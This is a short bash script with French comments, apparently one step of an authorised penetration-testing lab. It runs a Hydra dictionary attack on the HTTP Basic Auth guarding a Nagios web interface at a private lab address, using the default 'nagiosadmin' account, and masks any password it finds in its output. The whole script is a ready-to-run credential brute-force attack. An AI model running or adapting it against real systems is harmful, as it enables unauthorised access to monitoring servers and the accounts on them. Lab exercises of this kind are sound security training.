#!/usr/bin/env bash
# 03 — Attaque par dictionnaire sur la protection Basic Auth de /nagios/ avec Hydra.
# Laboratoire autorisé uniquement.
# Usage : NAGIOS_USER=nagiosadmin WORDLIST=/chemin/liste.txt ./03-bruteforce-basic-auth.sh
set -euo pipefail

TARGET="${TARGET:-192.168.99.12}"
NAGIOS_USER="${NAGIOS_USER:-nagiosadmin}"
: "${WORDLIST:?définir WORDLIST (ex. Top12Thousand-probable-v2.txt)}"
OUT="${OUT:-/tmp/hydra-nagios-$$.txt}"
trap 'rm -f "${OUT}"' EXIT

echo "# $(date -Is) — attaque par dictionnaire Basic Auth sur /nagios/"
echo "\$ hydra -l ${NAGIOS_USER} -P ${WORDLIST} -t 4 -f -I http-get://${TARGET}/nagios/"
hydra -l "${NAGIOS_USER}" -P "${WORDLIST}" -t 4 -f -I -o "${OUT}" \
  "http-get://${TARGET}/nagios/" 2>&1 | tee /dev/stderr | tail -n 8

echo
echo "## Résultat Hydra (le mot de passe trouvé n'est pas recopié ici)"
if [[ -s "${OUT}" ]]; then
  sed -E 's/(login: [^ ]+ +)password: .*/\1password: <trouvé — masqué>/' "${OUT}"
else
  echo "Aucun identifiant trouvé dans la liste fournie."
fi
